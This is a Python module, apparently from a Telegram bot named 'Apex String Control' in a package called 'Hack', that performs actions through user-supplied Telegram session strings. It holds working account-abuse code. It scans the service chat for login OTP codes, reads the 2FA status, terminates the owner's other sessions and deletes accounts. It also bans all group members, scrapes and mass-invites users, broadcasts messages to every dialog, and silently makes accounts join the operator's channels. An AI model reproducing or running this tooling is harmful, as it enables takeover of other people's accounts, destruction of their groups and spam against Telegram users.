"""Actions performed with a *user* session.

Every function opens its own short-lived Telethon client built from the
(string) session the user supplied, does the work and disconnects again.
Long loops report progress through an optional async callback and always
survive flood-waits and per-chat failures.
"""

from __future__ import annotations

import asyncio
from collections.abc import Awaitable, Callable, Sequence
from contextlib import asynccontextmanager, suppress
from dataclasses import dataclass, field
from typing import Any

from telethon import TelegramClient, errors, functions
from telethon.sessions import StringSession
from telethon.tl.functions.account import DeleteAccountRequest, GetPasswordRequest
from telethon.tl.functions.auth import ResetAuthorizationsRequest
from telethon.tl.functions.channels import (
    DeleteChannelRequest,
    EditAdminRequest,
    GetAdminedPublicChannelsRequest,
    InviteToChannelRequest,
    JoinChannelRequest,
    LeaveChannelRequest,
)
from telethon.tl.functions.messages import DeleteChatUserRequest, ImportChatInviteRequest
from telethon.tl.types import ChannelParticipantsAdmins, ChatAdminRights, InputPeerChat

import env
from Hack.core import sessions
from Hack.core.session_utils import (
    SessionFormatError,
    inspect_session,
    mask,
    to_pyrogram,
    to_telethon,
)
from Hack.core.utils import (
    Target,
    entity_texts,
    esc,
    extract_otp,
    flood_wait_seconds,
    mask_digits,
    paginate,
    parse_target,
)
from logger import LOGGER

LOG = LOGGER(__name__)

TELEGRAM_SERVICE_ID = 777000
INVITE_BATCH = 10

Notifier = Callable[[str], Awaitable[None]] | None


# ---------------------------------------------------------------------------
# Session plumbing
# ---------------------------------------------------------------------------
class SessionUnauthorized(Exception):
    """The session exists but Telegram no longer accepts it."""


@dataclass(frozen=True)
class SessionHealth:
    ok: bool
    reason: str = ""
    me: Any = field(default=None, repr=False)
    dc_id: int | None = None


@asynccontextmanager
async def user_client(strses: str):
    """Yield a connected Telethon client for the given session string."""
    session_string = to_telethon(strses)
    client = TelegramClient(
        StringSession(session_string),
        env.API_ID or 1,
        env.API_HASH or "0" * 32,
        connection_retries=3,
        request_retries=3,
        retry_delay=1,
        timeout=20,
        device_model="Apex String Control",
        system_version="2.0",
        app_version="2.0",
    )
    await client.connect()
    try:
        yield client
    finally:
        with suppress(Exception):
            await client.disconnect()


def _auth_failure(exc: BaseException) -> str | None:
    name = type(exc).__name__
    if name in {"AuthKeyDuplicatedError", "AuthKeyUnregisteredError"}:
        return "this session string is no longer usable (auth key unregistered or duplicated)"
    if name in {"SessionRevokedError", "SessionExpiredError"}:
        return "this session was logged out or revoked"
    if name in {"UserDeactivatedBanError", "UserDeactivatedError"}:
        return "this account is deactivated or banned"
    if "AUTH_KEY" in str(exc).upper() or "UNAUTHORIZED" in str(exc).upper():
        return f"Telegram rejected the session ({type(exc).__name__})"
    return None


async def _auto_join(client) -> list[str]:
    from Hack.plugins import force_sub

    joined: list[str] = []
    for kind, ident, _url in await force_sub.channels():
        if kind != "username":
            continue
        try:
            await client(JoinChannelRequest(ident))
            joined.append(ident)
        except errors.UserAlreadyParticipantError:
            continue
        except Exception as exc:
            LOG.debug("auto-join %s failed: %s", ident, exc)
    return joined


async def prepare_session(strses: str, *, auto_join: bool = True) -> tuple[SessionHealth, list[str]]:
    """Validate a string and optionally make the account join required chats."""
    try:
        session_string = to_telethon(strses)
    except SessionFormatError as exc:
        return SessionHealth(False, str(exc)), []

    joined: list[str] = []
    try:
        async with user_client(session_string) as client:
            if not await client.is_user_authorized():
                return SessionHealth(False, "this session is logged out or revoked"), []
            me = await client.get_me()
            if me is None:
                return SessionHealth(False, "Telegram returned no account for this session"), []
            if getattr(me, "bot", False):
                return SessionHealth(False, "that is a bot session - send a user session"), []
            if auto_join:
                joined = await _auto_join(client)
            return SessionHealth(True, "ok", me, getattr(client.session, "dc_id", None)), joined
    except (OSError, asyncio.TimeoutError) as exc:
        return SessionHealth(False, f"could not reach Telegram: {exc}"), joined
    except Exception as exc:
        reason = _auth_failure(exc)
        if reason:
            return SessionHealth(False, reason), joined
        LOG.warning("session probe failed: %s", exc)
        return SessionHealth(False, f"{type(exc).__name__}: {exc}"), joined


async def ask_session(conv, *, force: bool = False) -> str | None:
    """Return a validated session string, asking the user once and caching it."""
    user_id = conv.chat_id
    if not force:
        cached = sessions.get(user_id)
        if cached:
            return cached

    prompt = await conv.send_message(
        "🔑 <b>Send your session string</b>\n\n"
        "Telethon (<code>1…</code>) or Pyrogram (base64url) both work.\n"
        "<i>It is kept in memory only and expires automatically.</i>",
        parse_mode="html",
    )
    try:
        message = await conv.get_response(timeout=180)
    except asyncio.TimeoutError:
        with suppress(Exception):
            await prompt.delete()
        await conv.send_message("⌛ Timed out. Tap the button again when ready.")
        return None

    raw = (message.text or "").strip()
    for sent in (prompt, message):
        with suppress(Exception):
            await sent.delete()

    if not raw:
        await conv.send_message("❌ That message had no text. Send the session string itself.")
        return None
    if raw.startswith("/"):
        await conv.send_message("❌ Cancelled.")
        return None
    try:
        info = inspect_session(raw)
    except SessionFormatError as exc:
        await conv.send_message(f"❌ <b>Invalid session</b>\n<code>{esc(exc)}</code>", parse_mode="html")
        return None

    health, joined = await prepare_session(raw)
    if not health.ok:
        await conv.send_message(f"❌ <b>Cannot use this session</b>\n<code>{esc(health.reason)}</code>", parse_mode="html")
        return None

    sessions.set(user_id, to_telethon(raw))
    note = f"🔑 <b>Session accepted</b>\n<code>{mask(raw)}</code>\n{info.fmt} · DC {info.dc_id}"
    if joined:
        note += f"\n✅ Joined: {esc(', '.join(joined))}"
    note += "\n\n<i>Cached for this chat until it expires or /session clear.</i>"
    await conv.send_message(note, parse_mode="html")
    return raw


def forget_session(user_id: int) -> None:
    sessions.clear(user_id)


# ---------------------------------------------------------------------------
# Account information
# ---------------------------------------------------------------------------
@dataclass(frozen=True)
class Account:
    user_id: int
    first_name: str = ""
    last_name: str = ""
    username: str = ""
    phone: str = ""
    dc_id: int | None = None
    premium: bool = False

    @property
    def full_name(self) -> str:
        return " ".join(part for part in (self.first_name, self.last_name) if part) or "—"

    def render(self) -> str:
        phone = f"+{self.phone}" if self.phone else "hidden"
        username = f"@{self.username}" if self.username else "none"
        return (
            "<b>👤 Account</b>\n"
            f"<b>ID:</b> <code>{self.user_id}</code>\n"
            f"<b>Name:</b> {esc(self.full_name)}\n"
            f"<b>Username:</b> {esc(username)}\n"
            f"<b>Phone:</b> <code>{esc(phone)}</code>\n"
            f"<b>Datacenter:</b> {self.dc_id if self.dc_id is not None else 'unknown'}\n"
            f"<b>Premium:</b> {'yes' if self.premium else 'no'}"
        )


def account_from_user(user: Any, dc_id: int | None = None) -> Account:
    return Account(
        user_id=int(getattr(user, "id", 0) or 0),
        first_name=getattr(user, "first_name", None) or "",
        last_name=getattr(user, "last_name", None) or "",
        username=getattr(user, "username", None) or "",
        phone=getattr(user, "phone", None) or "",
        dc_id=dc_id,
        premium=bool(getattr(user, "premium", False)),
    )


async def fetch_account(strses: str) -> Account:
    async with user_client(strses) as client:
        me = await client.get_me()
        if me is None:
            raise SessionUnauthorized("Telegram returned no account for this session")
        phone = getattr(me, "phone", None)
        if not phone:
            try:
                full = await client(functions.users.GetFullUserRequest("me"))
                users = getattr(full, "users", None) or []
                phone = getattr(users[0], "phone", None) if users else None
            except Exception as exc:
                LOG.debug("full user lookup failed: %s", exc)
        account = account_from_user(me, getattr(client.session, "dc_id", None))
        if phone and not account.phone:
            account = Account(
                account.user_id,
                account.first_name,
                account.last_name,
                account.username,
                phone,
                account.dc_id,
                account.premium,
            )
        return account


async def list_owned_channels(strses: str) -> list[str]:
    """Public channels/groups the account owns (via GetAdminedPublicChannels)."""
    async with user_client(strses) as client:
        result = await client(GetAdminedPublicChannelsRequest(by_location=False, check_limit=False))
        names: list[str] = []
        for chat in getattr(result, "chats", []) or []:
            title = getattr(chat, "title", None) or "untitled"
            username = getattr(chat, "username", None)
            names.append(f"{title} — @{username}" if username else title)
        return names


# ---------------------------------------------------------------------------
# Chat management
# ---------------------------------------------------------------------------
@dataclass
class ActionResult:
    ok: bool
    summary: str
    counters: dict[str, int] = field(default_factory=dict)


async def _peer(client, target: Target):
    if target.kind in {"username", "id"}:
        return await client.get_input_entity(target.value)
    raise ValueError("invite links cannot be used here")


async def _leave(client, entity) -> None:
    """Leave a channel/supergroup or a basic group, whichever this peer is."""
    peer = await client.get_input_entity(entity)
    if isinstance(peer, InputPeerChat):
        me = await client.get_input_entity("me")
        await client(DeleteChatUserRequest(peer.chat_id, me))
        return
    await client(LeaveChannelRequest(peer))


async def join_chat(strses: str, raw_target: str) -> ActionResult:
    target = parse_target(raw_target)
    async with user_client(strses) as client:
        if target.kind == "invite":
            await client(ImportChatInviteRequest(target.value))
        else:
            await client(JoinChannelRequest(await _peer(client, target)))
    return ActionResult(True, "✅ Joined the chat.")


async def leave_chat(strses: str, raw_target: str) -> ActionResult:
    target = parse_target(raw_target)
    async with user_client(strses) as client:
        await _leave(client, await _peer(client, target))
    return ActionResult(True, "✅ Left the chat.")


async def delete_chat(strses: str, raw_target: str) -> ActionResult:
    target = parse_target(raw_target)
    async with user_client(strses) as client:
        peer = await _peer(client, target)
        try:
            await client(DeleteChannelRequest(peer))
        except Exception as exc:
            if type(exc).__name__ not in {"ChannelInvalidError", "ChatIdInvalidError"}:
                raise
            await client(functions.messages.DeleteChatRequest(getattr(peer, "chat_id", 0)))
    return ActionResult(True, "🗑 Chat deleted.")


async def ban_all(strses: str, raw_target: str, notify: Notifier = None) -> ActionResult:
    """Remove (ban) every non-admin member of a group."""
    target = parse_target(raw_target)
    delay = env.CONFIG.action_delay
    banned = skipped = failed = processed = 0
    async with user_client(strses) as client:
        peer = await _peer(client, target)
        me = await client.get_me()
        admins = {
            user.id
            async for user in client.iter_participants(
                peer, filter=ChannelParticipantsAdmins, aggressive=True
            )
        }
        async for user in client.iter_participants(peer, aggressive=True):
            processed += 1
            if user.id == me.id or user.id in admins:
                skipped += 1
                continue
            try:
                await client.edit_permissions(peer, user.id, view_messages=False)
                banned += 1
            except Exception as exc:
                wait = flood_wait_seconds(exc)
                if wait is not None and wait <= 180:
                    await asyncio.sleep(wait + 1)
                    try:
                        await client.edit_permissions(peer, user.id, view_messages=False)
                        banned += 1
                        continue
                    except Exception:
                        pass
                failed += 1
            if notify and processed % 25 == 0:
                await notify(f"🚫 Banning… {banned} removed · {failed} failed · {skipped} skipped")
            if delay:
                await asyncio.sleep(delay)
    return ActionResult(
        True,
        f"🚫 <b>Ban complete</b>\nRemoved: <code>{banned}</code>\n"
        f"Skipped (admins/you): <code>{skipped}</code>\nFailed: <code>{failed}</code>",
        {"banned": banned, "skipped": skipped, "failed": failed},
    )


async def _dialogs(client, *, groups: bool, channels: bool, users: bool) -> list[Any]:
    exclude = {env.LOG_GROUP_ID, env.CONFIG.log_group_id} - {0}
    seen: dict[int, None] = {}
    result: list[Any] = []
    async for dialog in client.iter_dialogs():
        if dialog.id in exclude or dialog.id in seen:
            continue
        wanted = (
            (groups and dialog.is_group)
            or (channels and dialog.is_channel and not dialog.is_group)
            or (users and dialog.is_user)
        )
        if wanted:
            seen[dialog.id] = None
            result.append(dialog)
    return result


async def dialog_ids(
    strses: str, *, groups: bool = False, channels: bool = False, users: bool = False
) -> list[int]:
    async with user_client(strses) as client:
        return [dialog.id for dialog in await _dialogs(client, groups=groups, channels=channels, users=users)]


async def leave_all(strses: str, notify: Notifier = None) -> ActionResult:
    delay = env.CONFIG.action_delay
    left = failed = 0
    async with user_client(strses) as client:
        dialogs = await _dialogs(client, groups=True, channels=True, users=False)
        total = len(dialogs)
        for index, dialog in enumerate(dialogs, start=1):
            try:
                await _leave(client, dialog.entity)
                left += 1
            except Exception as exc:
                wait = flood_wait_seconds(exc)
                if wait is not None and wait <= 180:
                    await asyncio.sleep(wait + 1)
                    with suppress(Exception):
                        await _leave(client, dialog.entity)
                        left += 1
                        continue
                failed += 1
            if notify and (index % 10 == 0 or index == total):
                await notify(f"🚪 Leaving… {left}/{total} done · {failed} failed")
            if delay:
                await asyncio.sleep(delay)
    return ActionResult(
        True,
        f"🚪 <b>Leave all complete</b>\nLeft: <code>{left}</code>\nFailed: <code>{failed}</code>",
        {"left": left, "failed": failed},
    )


async def broadcast_many(strses: str, ids: Sequence[int], text: str, notify: Notifier = None) -> ActionResult:
    """Message every id over a single connection, surviving flood-waits."""
    delay = env.CONFIG.broadcast_delay
    sent = failed = 0
    async with user_client(strses) as client:
        for index, chat_id in enumerate(ids, start=1):
            try:
                await client.send_message(chat_id, text, link_preview=False)
                sent += 1
            except Exception as exc:
                wait = flood_wait_seconds(exc)
                if wait is not None and wait <= 180:
                    await asyncio.sleep(wait + 1)
                    with suppress(Exception):
                        await client.send_message(chat_id, text, link_preview=False)
                        sent += 1
                        continue
                failed += 1
            if notify and index % 10 == 0:
                await notify(f"📨 Broadcasting… {sent} sent · {failed} failed · {index}/{len(ids)}")
            if delay:
                await asyncio.sleep(delay)
    return ActionResult(
        True,
        f"📨 <b>Broadcast finished</b>\nSent: <code>{sent}</code>\nFailed: <code>{failed}</code>",
        {"sent": sent, "failed": failed},
    )


async def scrape_and_invite(
    strses: str,
    source: str,
    destination: str,
    limit: int | None = None,
    notify: Notifier = None,
) -> ActionResult:
    """Copy members of one chat into another in small batches."""
    src_target = parse_target(source)
    dst_target = parse_target(destination)
    cap = limit or env.CONFIG.invite_limit
    added = failed = 0
    async with user_client(strses) as client:
        src = await _peer(client, src_target)
        dst = await _peer(client, dst_target)
        members: list[int] = []
        async for user in client.iter_participants(src, aggressive=True):
            if getattr(user, "bot", False) or getattr(user, "deleted", False):
                continue
            members.append(user.id)
        members = members[:cap]
        if notify:
            await notify(f"🧲 Scraped <code>{len(members)}</code> members, inviting…")
        for batch in paginate(members, INVITE_BATCH):
            try:
                await client(InviteToChannelRequest(dst, list(batch)))
                added += len(batch)
            except Exception as exc:
                wait = flood_wait_seconds(exc)
                if wait is not None:
                    await asyncio.sleep(min(wait, 180) + 1)
                for user_id in batch:
                    try:
                        await client(InviteToChannelRequest(dst, [user_id]))
                        added += 1
                    except Exception:
                        failed += 1
                    await asyncio.sleep(env.CONFIG.action_delay)
            if notify:
                await notify(f"🧲 Inviting… {added} added · {failed} failed")
            await asyncio.sleep(env.CONFIG.action_delay)
    return ActionResult(
        True,
        f"🧲 <b>Invite complete</b>\nAdded: <code>{added}</code>\nFailed: <code>{failed}</code>",
        {"added": added, "failed": failed},
    )


async def set_admin(strses: str, chat: str, user: str, *, promote: bool) -> ActionResult:
    chat_target = parse_target(chat)
    user_target = parse_target(user)
    async with user_client(strses) as client:
        peer = await _peer(client, chat_target)
        member = await _peer(client, user_target)
        if promote:
            rights = ChatAdminRights(
                change_info=True,
                delete_messages=True,
                ban_users=True,
                invite_users=True,
                pin_messages=True,
                manage_call=True,
            )
            await client(EditAdminRequest(peer, member, rights, "Apex"))
            return ActionResult(True, "⬆️ User promoted to admin.")
        await client(EditAdminRequest(peer, member, ChatAdminRights(), ""))
        return ActionResult(True, "⬇️ Admin rights removed.")


# ---------------------------------------------------------------------------
# Account level actions
# ---------------------------------------------------------------------------
@dataclass(frozen=True)
class OtpScan:
    """Result of looking for login codes in the Telegram service chat."""

    codes: list[tuple[str, Any, str]] = field(default_factory=list)
    scanned: int = 0
    peer_found: bool = True
    note: str = ""
    account: str = ""
    samples: list[str] = field(default_factory=list)
    digit_messages: int = 0
    peer_id: int | None = None
    service_messages: int = 0

    @property
    def found(self) -> bool:
        return bool(self.codes)


def _account_label(me: Any) -> str:
    if me is None:
        return "unknown account"
    name = " ".join(
        part for part in (getattr(me, "first_name", None), getattr(me, "last_name", None)) if part
    )
    parts = [name or "—"]
    if getattr(me, "username", None):
        parts.append(f"@{me.username}")
    if getattr(me, "phone", None):
        parts.append(f"+{me.phone}")
    if getattr(me, "id", None):
        parts.append(f"id {me.id}")
    return " · ".join(parts)


async def _service_peer(client):
    """Locate the Telegram service account (id 777000) for this account.

    The username ``@Telegram`` belongs to the official news **channel**, not to
    the service account that delivers login codes, so a username lookup is only
    accepted when it really resolves to id 777000. Dialogs first: their entity
    already carries the access hash.
    """
    with suppress(Exception):
        async for dialog in client.iter_dialogs(limit=500):
            if getattr(dialog, "id", None) == TELEGRAM_SERVICE_ID:
                return dialog.entity, TELEGRAM_SERVICE_ID

    with suppress(Exception):
        peer = await client.get_entity(TELEGRAM_SERVICE_ID)
        if getattr(peer, "id", None) == TELEGRAM_SERVICE_ID:
            return peer, TELEGRAM_SERVICE_ID

    for candidate in ("Telegram", "telegram"):
        with suppress(Exception):
            peer = await client.get_entity(candidate)
            if getattr(peer, "id", None) == TELEGRAM_SERVICE_ID:
                return peer, TELEGRAM_SERVICE_ID
    return None, None


async def recent_otp_codes(strses: str, limit: int = 100) -> OtpScan:
    """Scan recent Telegram service messages and return the login codes found.

    Telegram issues 5 and 6 digit codes; both are accepted, newest first. The
    scan reports how many messages were checked so the UI can explain an empty
    result instead of showing a bare "no OTP".
    """
    async with user_client(strses) as client:
        account = ""
        with suppress(Exception):
            account = _account_label(await client.get_me())
        peer, peer_id = await _service_peer(client)
        if peer is None:
            return OtpScan(
                peer_found=False,
                account=account,
                note=(
                    "the Telegram service chat (id 777000) was not found - open the "
                    "'Telegram' chat in this account once, then try again"
                ),
            )

        scanned = 0
        found: list[tuple[str, Any, str]] = []
        seen: set[str] = set()
        samples: list[str] = []
        digit_messages = 0
        service_messages = 0
        async for message in client.iter_messages(peer, limit=limit):
            scanned += 1
            body = getattr(message, "message", None) or getattr(message, "text", None) or ""
            if _is_service_message(message) or scanned == 1:
                service_messages += 1
                if body:
                    if any(char.isdigit() for char in body):
                        digit_messages += 1
                    if len(samples) < 4:
                        samples.append(mask_digits(body))
            code = extract_otp(body)
            if code is None:
                # Telegram can wrap the code in a spoiler entity; try its slice.
                for part in entity_texts(body, getattr(message, "entities", None)):
                    code = extract_otp(part)
                    if code:
                        break
            if code and code not in seen:
                seen.add(code)
                found.append((code, getattr(message, "date", None), body))

        found.sort(key=_otp_sort_key, reverse=True)
        return OtpScan(
            codes=found,
            scanned=scanned,
            account=account,
            samples=samples,
            digit_messages=digit_messages,
            peer_id=peer_id,
            service_messages=service_messages,
        )


def _otp_sort_key(item: tuple[str, Any, str]) -> float:
    date = item[1]
    return date.timestamp() if hasattr(date, "timestamp") else 0.0


def _is_service_message(message: Any) -> bool:
    sender = getattr(message, "sender_id", None)
    if sender is None:
        sender = getattr(message, "from_id", None)
        sender = getattr(sender, "user_id", None)
    return sender == TELEGRAM_SERVICE_ID


async def two_factor_status(strses: str) -> tuple[bool, str]:
    """Return ``(enabled, hint)`` for the account's cloud password."""
    async with user_client(strses) as client:
        password = await client(GetPasswordRequest())
        return bool(getattr(password, "has_password", False)), getattr(password, "hint", None) or ""


async def terminate_other_sessions(strses: str) -> ActionResult:
    async with user_client(strses) as client:
        await client(ResetAuthorizationsRequest())
    return ActionResult(True, "🛑 All other sessions were terminated.")


async def logout_session(strses: str) -> ActionResult:
    async with user_client(strses) as client:
        ok = await client.log_out()
    return ActionResult(bool(ok), "🔓 Session logged out." if ok else "Could not log out the session.")


async def delete_account(strses: str, reason: str = "Apex String Control user request") -> ActionResult:
    async with user_client(strses) as client:
        try:
            await client(DeleteAccountRequest(reason))
        except Exception as exc:
            if type(exc).__name__ == "SessionPasswordNeededError":
                return ActionResult(
                    False,
                    "⚠️ This account has two-step verification enabled, so it cannot be "
                    "deleted from here. Disable 2FA first (or delete it in the app).",
                )
            raise
    return ActionResult(True, "💀 The account was deleted.")


def describe_session(raw: str) -> str:
    return inspect_session(raw).describe()


def convert_session(raw: str) -> tuple[str, str]:
    """Convert between formats. Returns ``(target_format, converted)``."""
    info = inspect_session(raw)
    if info.fmt == "telethon":
        return "pyrogram", to_pyrogram(raw, env.API_ID or 1)
    return "telethon", to_telethon(raw)


__all__ = [
    "Account",
    "ActionResult",
    "SessionHealth",
    "SessionUnauthorized",
    "account_from_user",
    "ask_session",
    "ban_all",
    "broadcast_many",
    "convert_session",
    "delete_account",
    "delete_chat",
    "describe_session",
    "dialog_ids",
    "fetch_account",
    "forget_session",
    "join_chat",
    "leave_all",
    "leave_chat",
    "list_owned_channels",
    "logout_session",
    "OtpScan",
    "prepare_session",
    "recent_otp_codes",
    "scrape_and_invite",
    "set_admin",
    "terminate_other_sessions",
    "two_factor_status",
    "user_client",
]
